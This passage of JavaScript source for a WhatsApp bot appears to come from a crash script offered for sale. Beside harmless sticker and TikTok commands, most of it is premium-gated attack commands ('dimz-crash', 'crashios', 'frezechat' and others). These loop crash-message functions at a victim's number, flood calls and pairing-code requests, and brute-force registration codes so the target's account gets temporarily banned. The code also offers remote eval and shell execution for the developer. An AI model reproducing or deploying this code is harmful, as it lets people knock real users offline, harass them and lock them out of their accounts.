  if (!DevOnly) return
  sock.public = false;
  xreplyWithButton(`*Success Change Mode Public To Self*`);
}
break
case 'tourl': {    
    let q = m.quoted ? m.quoted : m;
    if (!q || !q.download) return kontolreply(`Reply to an Image or Video with command ${prefix + command}`);
    
    let mime = q.mimetype || '';
    if (!/image\/(png|jpe?g|gif)|video\/mp4/.test(mime)) {
        return kontolreply('Only images or MP4 videos are supported!');
    }

    let media;
    try {
        media = await q.download();
    } catch (error) {
        return kontolreply('Failed to download media!');
    }

    const uploadImage = require('./database/pusat/Data6');
    const uploadFile = require('./database/pusat/Data7');
    let isTele = /image\/(png|jpe?g|gif)|video\/mp4/.test(mime);
    let link;
    try {
        link = await (isTele ? uploadImage : uploadFile)(media);
    } catch (error) {
        return kontolreply('Failed to upload media!');
    }

    xreplyWithButton(`(no expiration date/unknown)\n ${link}`)
}
break
case 'sticker': case 's': {
  if (!quoted) return xreplyWithButton(`Reply Image or Video with command ${prefix + command}`);
  
  if (/image/.test(mime)) {
    let media = await quoted.download();
    let encmedia = await sock.sendImageAsSticker(from, media, m, { packname: global.packname, author: global.author });
    await fs.unlinkSync(encmedia);
  } else if (/video/.test(mime)) {
    if ((quoted.msg || quoted).seconds > 11) return kontolreply('max 10s');
    
    let media = await quoted.download();
    let encmedia = await sock.sendVideoAsSticker(from, media, m, { packname: global.packname, author: global.author });
    await fs.unlinkSync(encmedia);
  } else {
    return kontolreply(`Send Image or Video with command ${prefix + command}\nvideo duration only 1-9s`);
  }
}
break;
case 'brat': {
            if (!q) return xreplyWithButton(`Send command with text. ${prefix + command} Rizxvelz`)
            const imageUrl = `https://brat.caliphdev.com/api/brat?text=${q}`
            await makeStickerFromUrl(imageUrl, sock, m);
        }
       break
case 'tes':
case 'status': {
xreplyWithButton(`*Connect*`)
}
break
//END
case "joingc": case "join": {
if (!DevOnly) return xreplyWithButton(`woi, lu siapa?`)
if (!q) return kontolreply(example("linkgcnya"))
let result = args[0].split("https://chat.whatsapp.com/")[1];
let target = await sock.groupAcceptInvite(result);
m.reply(`Berhasil`)
}
break



//TIKTOK CASE		
case 'tiktok': 
      case'tt':{
        if (!qtext) return xreplyWithButton(`Send command with link. ${prefix + command} https://`);
         let res = await tiktok(qtext);          
         if (res && res.data && res.data.data) {
            let images = res.data.data.images || [];
            let play = res.data.data.play;
            let lagu = res.data.data.music

            const getMimeType = async (url) => {
                try {
                    const response = await axios.head(url);
                    return response.headers['content-type'];
                } catch (error) {
                    console.error(error);
                    return
                }
            };

            let mimeType = await getMimeType(play);
            
            if (mimeType && mimeType.startsWith('video/')) {
                await sock.sendMessage(m.chat, {
                    video: { url: play },
                    caption: "Successfully downloaded video from TikTok"
                },{quoted:m});
            } else if (images.length > 0) {
                let totalImages = images.length;
                let estimatedTime = totalImages * 4;
                let message = `Estimasi waktu pengiriman gambar: ${estimatedTime} detik.`;
                await sock.sendMessage(m.chat, { text: message },{quoted:m});

                const sendImageWithDelay = async (url, index) => {
                    let caption = `Gambar ke-${index + 1}`;
                    await sock.sendMessage(m.chat, { image: { url }, caption: caption },{quoted:m});
                };
                await sock.sendMessage(m.chat, { audio: { url: lagu }, mimetype: "audio/mpeg" },{quoted:m})

                for (let i = 0; i < images.length; i++) {
                    await sendImageWithDelay(images[i], i);
                    await new Promise(resolve => setTimeout(resolve, 4000));
                }
            } else {
                console.log('No valid video or images found.');
                await sock.sendMessage(m.chat, {
                    text: "No media found or an error occurred while retrieving media."
                },{quoted:m});
            }
        } else {
            console.error('Error: Invalid response structure', res);
            await sock.sendMessage(m.chat, {
                text: "No media found or an error occurred while retrieving media."
            },{quoted:m});
        }
      }
      break
      
// END
//META AI CASE

case 'meta-ai': {
  if (!qtext) return xreplyWithButton('Send Text / Question');
            try {
                const apiUrl = `https://restapii.rioooxdzz.web.id/api/metaai?message=${encodeURIComponent(qtext)}`;
                const response = await fetch(apiUrl);
                const mark = await response.json();

                const ress = mark.result.meta || 'Maaf, saya tidak bisa memahami permintaan Anda. Mungkin pertanyaanmu stress / nguawor';

                await sock.sendMessage(m.chat, { text: ress }, {quoted:m});
                
} catch (error) {
    console.error("Terjadi kesalahan segera hubungi developer!!!:", error.message);
}
}
break
case 'dimz-crash': {
  try {
    if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
    if (!q) return kontolreply(example("628xxx or tag @user"))

    let mentionedJid;
    if (m.mentionedJid?.length > 0) {
        mentionedJid = m.mentionedJid[0];
    } else {
        let jidx = q.replace(/[^0-9]/g, "");
        if (jidx.startsWith('0')) return kontolreply(example("62xxx"))
        mentionedJid = `${jidx}@s.whatsapp.net`;
        lockNum = `${jidx}`;
    }

    let target = mentionedJid;
    let lock = lockNum;
    let teks = `\`「 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 」\`
    
𖥂 𝐓𝐚𝐫𝐠𝐞𝐭 : *${lock}*
𖥂 𝐂𝐦𝐧𝐝 : *${command}*`
xreplybugbutton(teks)
////////// Sending Bugs //////////
for (let i = 0; i < 100; i++) {
await delaycrash(target);
await sleep(2000);
await crashinvis(target);
await sleep(2000) 
await CrashCursor(target);
await sleep(2000);
}
////////// Succes Bugs //////////
  } catch (err) {
    console.error(err);
    kontolreply(`succes to send virus to ${target}`);
}
}
break
case 'dimz-blank': {
  try {
    if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
    if (!q) return kontolreply(example("628xxx or tag @user"))

    let mentionedJid;
    if (m.mentionedJid?.length > 0) {
        mentionedJid = m.mentionedJid[0];
    } else {
        let jidx = q.replace(/[^0-9]/g, "");
        if (jidx.startsWith('0')) return kontolreply(example("62xxx"))
        mentionedJid = `${jidx}@s.whatsapp.net`;
        lockNum = `${jidx}`;
    }

    let target = mentionedJid;
    let lock = lockNum;
    let teks = `\`「 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 」\`
    
𖥂 𝐓𝐚𝐫𝐠𝐞𝐭 : *${lock}*
𖥂 𝐂𝐦𝐧𝐝 : *${command}*`
xreplybugbutton(teks)
////////// Sending Bugs //////////
for (let i = 0; i < 50; i++) {
await DimzUIxFC(target);
await sleep(1000);
await DimzUIxFC(target);
await sleep(1000);
await DimzUIxFC(target);
await sleep(1000);
await DimzBlankXDelay(target);
await sleep(1000);
await DimzBlankXDelay(target);
await sleep(1000);
await DimzBlankXDelay(target);
await sleep(1000);
}
////////// Succes Bugs //////////
  } catch (err) {
    console.error(err);
    kontolreply(`succes to send virus to ${target}`);
}
}
break
case 'dimz-invis': {
  try {
    if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
    if (!q) return kontolreply(example("628xxx or tag @user"))

    let mentionedJid;
    if (m.mentionedJid?.length > 0) {
        mentionedJid = m.mentionedJid[0];
    } else {
        let jidx = q.replace(/[^0-9]/g, "");
        if (jidx.startsWith('0')) return kontolreply(`Example: ${command} 628xxx`);
        mentionedJid = `${jidx}@s.whatsapp.net`;
        lockNum = `${jidx}`;
    }

    let target = mentionedJid;
    let lock = lockNum;
    let teks = `\`「 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 」\`
    
𖥂 𝐓𝐚𝐫𝐠𝐞𝐭 : *${lock}*
𖥂 𝐂𝐦𝐧𝐝 : *${command}*`
xreplybugbutton(teks)
////////// Sending Bugs //////////
for (let i = 0; i < 50; i++) {
await DimzBetaXxV5(target);
await sleep(1000);
await DimzBetaXxV5(target);
await sleep(1000);
await DimzinvisForclose(target);
await sleep(1000);
await DimzinvisForclose(target);
await sleep(1000);
}
////////// Succes Bugs //////////
  } catch (err) {
    console.error(err);
    kontolreply(`succes to send virus to ${target}`);
}
}
break
case 'spamcall': {
  try {
    if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
    if (!q) return kontolreply(example("628xxx or tag @user"))

    let mentionedJid;
    if (m.mentionedJid?.length > 0) {
        mentionedJid = m.mentionedJid[0];
    } else {
        let jidx = q.replace(/[^0-9]/g, "");
        if (jidx.startsWith('0')) return kontolreply(`Example: ${command} 628xxx`);
        mentionedJid = `${jidx}@s.whatsapp.net`;
        lockNum = `${jidx}`;
    }

    let target = mentionedJid;
    let lock = lockNum;
    let teks = `\`「 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 」\`
    
𖥂 𝐓𝐚𝐫𝐠𝐞𝐭 : *${lock}*
𖥂 𝐂𝐦𝐧𝐝 : *${command}*`
xreplybugbutton(teks)
////////// Sending Bugs //////////
for (let r = 0; r < 10000; r++) {
await sendOfferCall(target);
await sendOfferVideoCall(target);
}
////////// Succes Bugs //////////
  } catch (err) {
    console.error(err);
    kontolreply(`succes to send virus to ${target}`);
}
}
break
case 'dimz-force': {
  try {
    if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
    if (!q) return kontolreply(example("628xxx or tag @user"))

    let mentionedJid;
    if (m.mentionedJid?.length > 0) {
        mentionedJid = m.mentionedJid[0];
    } else {
        let jidx = q.replace(/[^0-9]/g, "");
        if (jidx.startsWith('0')) return kontolreply(`Example: ${command} 628xxx`);
        mentionedJid = `${jidx}@s.whatsapp.net`;
        lockNum = `${jidx}`;
    }

    let target = mentionedJid;
    let lock = lockNum;
    let teks = `\`「 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 」\`
    
𖥂 𝐓𝐚𝐫𝐠𝐞𝐭 : *${lock}*
𖥂 𝐂𝐦𝐧𝐝 : *${command}*`
xreplybugbutton(teks)
////////// Sending Bugs //////////
for (let i = 0; i < 100; i++) {
await MisteryHow(target);
await sleep(1000);
await InvisibleFc(target);
await sleep(1000);
}
////////// Succes Bugs //////////
  } catch (err) {
    console.error(err);
    kontolreply(`succes to send virus to ${target}`);
}
}
break
case 'dimz-invis2': {
  try {
    if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
    if (!q) return kontolreply(example("628xxx or tag @user"))

    let mentionedJid;
    if (m.mentionedJid?.length > 0) {
        mentionedJid = m.mentionedJid[0];
    } else {
        let jidx = q.replace(/[^0-9]/g, "");
        if (jidx.startsWith('0')) return kontolreply(`Example: ${command} 628xxx`);
        mentionedJid = `${jidx}@s.whatsapp.net`;
        lockNum = `${jidx}`;
    }

    let target = mentionedJid;
    let lock = lockNum;
    let teks = `\`「 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 」\`
    
𖥂 𝐓𝐚𝐫𝐠𝐞𝐭 : *${lock}*
𖥂 𝐂𝐦𝐧𝐝 : *${command}*`
xreplybugbutton(teks)
////////// Sending Bugs //////////
for (let i = 0; i < 50; i++) {
await Dimzxdelay(target);
await sleep(1000);
await Dimzxdelay(target);
await sleep(1000);
await DimzDelay(target);
await sleep(1000);
await DimzDelay(target);
await sleep(1000);
await DimzDelay(target);
await sleep(1000);
await DimzDelayNewCtrl(target);
await sleep(1000);
await DimzDelayNewCtrl(target);
await sleep(1000);
}
////////// Succes Bugs //////////
  } catch (err) {
    console.error(err);
    kontolreply(`succes to send virus to ${target}`);
}
}
break
case 'dimz-dozer': {
  try {
    if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
    if (!q) return kontolreply(example("628xxx or tag @user"))

    let mentionedJid;
    if (m.mentionedJid?.length > 0) {
        mentionedJid = m.mentionedJid[0];
    } else {
        let jidx = q.replace(/[^0-9]/g, "");
        if (jidx.startsWith('0')) return kontolreply(`Example: ${command} 628xxx`);
        mentionedJid = `${jidx}@s.whatsapp.net`;
        lockNum = `${jidx}`;
    }

    let target = mentionedJid;
    let lock = lockNum;
    let teks = `\`「 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 」\`
    
𖥂 𝐓𝐚𝐫𝐠𝐞𝐭 : *${lock}*
𖥂 𝐂𝐦𝐧𝐝 : *${command}*`
xreplybugbutton(teks)
////////// Sending Bugs //////////
for (let i = 0; i < 50; i++) {
await Dimzdozzer(target);
await sleep(1000);
await Dimzdozzer(target);
await sleep(1000);
await Dimzdozzer(target);
await sleep(1000);
await Dimzdozzer(target);
await sleep(1000);
}
////////// Succes Bugs //////////
  } catch (err) {
    console.error(err);
    kontolreply(`succes to send virus to ${target}`);
}
}
break
case 'protox-dimz': {
  try {
    if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
    if (!q) return kontolreply(example("628xxx or tag @user"))

    let mentionedJid;
    if (m.mentionedJid?.length > 0) {
        mentionedJid = m.mentionedJid[0];
    } else {
        let jidx = q.replace(/[^0-9]/g, "");
        if (jidx.startsWith('0')) return kontolreply(`Example: ${command} 628xxx`);
        mentionedJid = `${jidx}@s.whatsapp.net`;
        lockNum = `${jidx}`;
    }

    let target = mentionedJid;
    let lock = lockNum;
    let teks = `\`「 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 」\`
    
𖥂 𝐓𝐚𝐫𝐠𝐞𝐭 : *${lock}*
𖥂 𝐂𝐦𝐧𝐝 : *${command}*`
xreplybugbutton(teks)
////////// Sending Bugs //////////
for (let i = 0; i < 10; i++) {
await protocolzen(target);
await sleep(150);
await ProtoX(target);
await sleep(150);
}
////////// Succes Bugs //////////
  } catch (err) {
    console.error(err);
    kontolreply(`succes to send virus to ${target}`);
}
}
break
case 'xandros-ui':
case 'blank-ui': {
  try {
    if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
    if (!q) return kontolreply(example("628xxx or tag @user"))

    let mentionedJid;
    if (m.mentionedJid?.length > 0) {
        mentionedJid = m.mentionedJid[0];
    } else {
        let jidx = q.replace(/[^0-9]/g, "");
        if (jidx.startsWith('0')) return kontolreply(`Example: ${command} 628xxx`);
        mentionedJid = `${jidx}@s.whatsapp.net`;
        lockNum = `${jidx}`;
    }

    let target = mentionedJid;
    let lock = lockNum;
    let teks = `\`「 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 」\`
    
𖥂 𝐓𝐀𝐑𝐆𝐄𝐓 : *${lock}*
𖥂 𝐕𝐈𝐑𝐔𝐒 : *${command}*`
xreplybugbutton(teks)
////////// Sending Bugs //////////
for (let i = 0; i < 50; i++) {
await DimzBlankNotific(target);
await sleep(1000);
await DimzBlankNotific(target);
await sleep(1000);
await Dimzblankinco(target);
await sleep(1000);
await Dimzblankinco(target);
await sleep(1000);
await Dimzblank(target);
await sleep(1000);
await Dimzblank(target);
await sleep(1000);
}
////////// Succes Bugs //////////
  } catch (err) {
    console.error(err);
    kontolreply(`succes to send virus to ${target}`);
}
}
break
case 'xdelayui':
case 'frezechat': {
  try {
    if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
    if (!q) return kontolreply(example("628xxx or tag @user"))

    let mentionedJid;
    if (m.mentionedJid?.length > 0) {
        mentionedJid = m.mentionedJid[0];
    } else {
        let jidx = q.replace(/[^0-9]/g, "");
        if (jidx.startsWith('0')) return kontolreply(`Example: ${command} 628xxx`);
        mentionedJid = `${jidx}@s.whatsapp.net`;
        lockNum = `${jidx}`;
    }

    let target = mentionedJid;
    let lock = lockNum;
    let teks = `\`「 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 」\`
    
𖥂 𝐓𝐀𝐑𝐆𝐄𝐓 : *${lock}*
𖥂 𝐕𝐈𝐑𝐔𝐒 : *${command}*`
xreplybugbutton(teks)
////////// Sending Bugs //////////
for (let i = 0; i < 50; i++) {
await DimzuiXDelay(target);
await sleep(1000);
await DimzuiXDelayInvis(target);
await sleep(1000);
await DimzuiXDelayInvis(target);
await sleep(1000);
await DimzFreeze(target);
await sleep(1000);
await DimzFreeze(target);
await sleep(1000);
}
////////// Succes Bugs //////////
  } catch (err) {
    console.error(err);
    kontolreply(`succes to send virus to ${target}`);
}
}
break
case 'uiforce': {
  try {
    if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
    if (!q) return kontolreply(example("628xxx or tag @user"))

    let mentionedJid;
    if (m.mentionedJid?.length > 0) {
        mentionedJid = m.mentionedJid[0];
    } else {
        let jidx = q.replace(/[^0-9]/g, "");
        if (jidx.startsWith('0')) return kontolreply(`Example: ${command} 628xxx`);
        mentionedJid = `${jidx}@s.whatsapp.net`;
        lockNum = `${jidx}`;
    }

    let target = mentionedJid;
    let lock = lockNum;
    let teks = `\`「 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 」\`
    
𖥂 𝐓𝐀𝐑𝐆𝐄𝐓 : *${lock}*
𖥂 𝐕𝐈𝐑𝐔𝐒 : *${command}*`
xreplybugbutton(teks)
////////// Sending Bugs //////////
for (let i = 0; i < 50; i++) {
await DimzFcUi(target);
await sleep(1000);
await FcUi(target);
await sleep(1000);
await FcUi(target);
await sleep(1000);
await FcUi(target);
await sleep(1000);
}
////////// Succes Bugs //////////
  } catch (err) {
    console.error(err);
    kontolreply(`succes to send virus to ${target}`);
}
}
break
case 'xios':
case 'crashios': {
  try {
    if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
    if (!q) return kontolreply(example("628xxx or tag @user"))

    let mentionedJid;
    if (m.mentionedJid?.length > 0) {
        mentionedJid = m.mentionedJid[0];
    } else {
        let jidx = q.replace(/[^0-9]/g, "");
        if (jidx.startsWith('0')) return kontolreply(`Example: ${command} 628xxx`);
        mentionedJid = `${jidx}@s.whatsapp.net`;
        lockNum = `${jidx}`;
    }

    let target = mentionedJid;
    let lock = lockNum;
    let teks = `\`「 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 」\`
    
𖥂 𝐓𝐀𝐑𝐆𝐄𝐓 : *${lock}*
𖥂 𝐕𝐈𝐑𝐔𝐒 : *${command}*`
xreplybugbutton(teks)
////////// Sending Bugs //////////
for (let i = 0; i < 50; i++) {
await XIos(target);
await sleep(1000);
await XIos(target);
await sleep(1000);
await crashios(target);
await sleep(1000);
await crashios(target);
await sleep(1000);
}
////////// Succes Bugs //////////
  } catch (err) {
    console.error(err);
    kontolreply(`succes to send virus to ${target}`);
}
}
break
case 'trashios':
case 'locios': {
  try {
    if (!PremOnly && !DevOnly) return xreplyWithButton("*You are not a Premium User*");
    if (!q) return kontolreply(example("628xxx or tag @user"))

    let mentionedJid;
    if (m.mentionedJid?.length > 0) {
        mentionedJid = m.mentionedJid[0];
    } else {
        let jidx = q.replace(/[^0-9]/g, "");
        if (jidx.startsWith('0')) return kontolreply(`Example: ${command} 628xxx`);
        mentionedJid = `${jidx}@s.whatsapp.net`;
        lockNum = `${jidx}`;
    }

    let target = mentionedJid;
    let lock = lockNum;
    let teks = `\`「 𝐀𝐓𝐓𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐔𝐂𝐂𝐄𝐒𝐒 」\`
    
𖥂 𝐓𝐀𝐑𝐆𝐄𝐓 : *${lock}*
𖥂 𝐕𝐈𝐑𝐔𝐒 : *${command}*`
xreplybugbutton(teks)
////////// Sending Bugs //////////
for (let i = 0; i < 50; i++) {
await ios(target);
await sleep(1000);
await ios(target);
await sleep(1000);
await trashios(target);
await sleep(1000);
await trashios(target);
await sleep(1000);
}
////////// Succes Bugs //////////
  } catch (err) {
    console.error(err);
    kontolreply(`succes to send virus to ${target}`);
}
}
break

case "cekidch": case "idch": {
if (!text) return kontolreply(example("linkchnya"))
if (!text.includes("https://whatsapp.com/channel/")) return kontolreply("Link tautan tidak valid")
let result = text.split('https://whatsapp.com/channel/')[1]
let res = await sock.newsletterMetadata("invite", result)
let teks = `${res.id}
`
return xreplyWithButton(teks)
}
break
case "tqto":
case "thanksto":{
xreplyWithButton(`
╭──( 𝖳𝖧𝖠𝖭𝖪𝖲 𝖳𝖮 ) 
│𝐃𝐢𝐦𝐳 𝐎𝐟𝐟𝐢𝐜𝐢𝐚𝐥 </𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫/>
│𝐎𝐫𝐚𝐧𝐠 𝐓𝐮𝐚 </𝐒𝐮𝐩𝐨𝐫𝐭
│𝐀𝐥𝐥𝐚𝐡 𝐒𝐰𝐭 </𝐌𝐲 𝐆𝐨𝐨𝐝/>
│ > all yang udah support 
╰─────────────────
`) 
}
break
case "reactch": {
 if (!DevOnly && !PremOnly) return xreplyWithButton(mess.owner);
 if (!text || !args[0] || !args[1]) 
 return kontolreply(example("linkch 😐"));
 if (!args[0].includes("https://whatsapp.com/channel/")) 
 return kontolreply("Link tautan tidak valid")
 let result = args[0].split('/')[4]
 let serverId = args[0].split('/')[5]
 let res = await sock.newsletterMetadata("invite", result) 
 await sock.newsletterReactMessage(res.id, serverId, args[1])
 xreplyWithButton(`Berhasil mengirim reaction ${args[1]} ke dalam channel ${res.name}`)
}
break
case "buysc": {
let teks = `*P.O GTRD V2 VVIP*
[ ! ] List Harga

*_\`Price Sc｜\` Rp10K_*
*_\`Price Ress｜\` Rp20K._*
*_\`Price Pt｜\` Rp40K_*

\`[ MINAT PV? ]\`
WA : wa.me/6285520956391`
  const media = await prepareWAMessageMedia({ image: ApocalypseCrash }, { upload: sock.waUploadToServer });

  const msg = generateWAMessageFromContent(m.chat, proto.Message.fromObject({
    viewOnceMessage: {
      message: {
        messageContextInfo: {
          mentionedJid: [m.sender],
          isForwarded: true,
          forwardingScore: 999,
          forwardedNewsletterMessageInfo: {
            newsletterJid: "120363419434710902@newsletter", // GANTI ID
            newsletterName: "𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 || 𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 - ( 🕊 ) -",
            serverMessageId: 1
          }
        },
        interactiveMessage: {
          header: {
            hasMediaAttachment: true,
            imageMessage: media.imageMessage,
            title: teks
          },
          body: { text: "" },
          footer: { text: "⏤͟͟͞͞☆ 𝗫𝗜𝗢𝗡 「  」" },
          nativeFlowMessage: {
            buttons: [
              {
                name: "cta_url",
                buttonParamsJson: JSON.stringify({
                  display_text: "Contact Owner",
                  url: "https://wa.me/6285520956391",
                  merchant_url: "https://wa.me/6285520956391"
                })
              }
            ]
          }
        }
      }
    }
  }), { userJid: m.chat, quoted: lol });

  sock.relayMessage(m.chat, msg.message, { messageId: msg.key.id });
}
break
case 'spam-pair': {
				if (!DevOnly && !PremOnly) return xreplyWithButton(mess.owner);
				if (!q) return kontolreply(example("62xxx|100"));
				let [peenis, pepekk = "200"] = q.split("|")
				await xreplyWithButton(`</> 𝙎𝙪𝙘𝙘𝙚𝙨 𝙎𝙥𝙖𝙢 𝘾𝙤𝙙𝙚〽️`)
				let target = peenis.replace(/[^0-9]/g, '').trim()
				let {
					default: makeWaSocket,
					useMultiFileAuthState,
					fetchLatestBaileysVersion
				} = require('@whiskeysockets/baileys')
				let {
					state
				} = await useMultiFileAuthState('Spam Code')
				let {
					version
				} = await fetchLatestBaileysVersion()
				let sucked = await makeWaSocket({
					auth: state,
					version,
					logger: pino({
						level: 'fatal'
					})
				})
				for (let i = 0; i < pepekk; i++) {
					await sleep(1500)
					let prc = await sucked.requestPairingCode(target)
					await console.log(`# Succes Spam Pairing Code - Number : ${target} - Code : ${prc}`)
				}
				await sleep(15000)
			}
break
case 'tempban': {
    if (!DevOnly && !PremOnly) return xreplyWithButton(mess.owner);
    if (args.length < 1) return kontolreply(example("62xxx"));
    
    const xtarget = args[0];
    // Memastikan nomor telepon dimulai dengan '62' dan memiliki panjang yang sesuai
    if (!/^62\d{8,}$/.test(xtarget)) return kontolreply(example("62xxx"));
    
    const APOCALYPSECountryCode = '62'; // Kode negara Indonesia
    const APOCALYPSENumber = xtarget.replace('@s.whatsapp.net', '');
    const APOCALYPSEmerge = `${APOCALYPSECountryCode}${APOCALYPSENumber}`;
    const APOCALYPSEMention = APOCALYPSEmerge + '@s.whatsapp.net';
    
    await xreplyWithButton(`</> 𝐓𝐞𝐦𝐩𝐁𝐚𝐧〽️`);
    
    try {
        const {
            stateAPOCALYPSE,
            saveCredsAPOCALYPSE
        } = await useMultiFileAuthState('./Band');
        
        const APOCALYPSERequest = await sock.requestRegistrationCode({
            phoneNumber: '+' + APOCALYPSECountryCode + `${APOCALYPSENumber}`,
            phoneNumberCountryCode: APOCALYPSECountryCode,
            phoneNumberNationalNumber: `${APOCALYPSENumber}`,
            phoneNumberMobileCountryCode: 724,
            method: 'sms'
        });
    } catch (err) {
        console.error(err);
    }

    for (let i = 0; i < 10000; i++) {
        try {
            var APOCALYPSEPrefix = Math.floor(Math.random() * 999);
            var APOCALYPSESuffix = Math.floor(Math.random() * 999);
            await sock.register(`${APOCALYPSEPrefix}-${APOCALYPSESuffix}`);
        } catch (err) {
            console.log(`${APOCALYPSEPrefix}-${APOCALYPSESuffix}`);
        }
    }
}
break
case "owner":
case "xowner": {
  let namaown = `XION - DIMZl  ϟ`
  let NoOwn = `6285520956391`
  var contact = generateWAMessageFromContent(m.chat, proto.Message.fromObject({
    contactMessage: {
      displayName: namaown,
      vcard: `BEGIN:VCARD\nVERSION:3.0\nN:;;;;\nFN:${namaown}\nitem1.TEL;waid=${NoOwn}:+${NoOwn}\nitem1.X-ABLabel:Ponsel\nX-WA-BIZ-DESCRIPTION:FOR DARK CRASH\nX-WA-BIZ-NAME:[[ ༑ F.D.C ⿻ 𝐏𝐔𝐁𝐋𝐢𝐂 ༑ ]]\nEND:VCARD`
    }
  }), {
    userJid: m.chat,
    quoted: lol
  })
  sock.relayMessage(m.chat, contact.message, {
    messageId: contact.key.id
  })
}
break


//END
//END
//======================================================\\
default:
if (budy.startsWith('=>')) {
if (!DevOnly) return
function Return(sul) {
sat = JSON.stringify(sul, null, 2)
bang = util.format(sat)
if (sat == undefined) {
bang = util.format(sul)}
return m.reply(bang)}
try {
m.reply(util.format(eval(`(async () => { return ${budy.slice(3)} })()`)))
} catch (e) {
m.reply(String(e))}}
if (budy.startsWith('>')) {
if (!DevOnly) return
try {
let evaled = await eval(budy.slice(2))
if (typeof evaled !== 'string') evaled = require('util').inspect(evaled)
await m.reply(evaled)
} catch (err) {
await m.reply(String(err))
}
}
//=========================================================\\
if (budy.startsWith('$')) {
if (!DevOnly) return
require("child_process").exec(budy.slice(2), (err, stdout) => {
if (err) return m.reply(`${err}`)
if (stdout) return m.reply(stdout)
})
}
//========================================================\\
}
} catch (err) {
// sock.sendMessage(m.chat, {text: require('util').format(err)}, { quoted: m })
console.log('\x1b[1;31m'+err+'\x1b[0m')
}
}
//========================================================\\
let file = require.resolve(__filename)
require('fs').watchFile(file, () => {
require('fs').unwatchFile(file)
console.log('\x1b[0;32m'+__filename+' \x1b[1;32mupdated!\x1b[0m')
delete require.cache[file]
require(file)
})
//==========================================================\\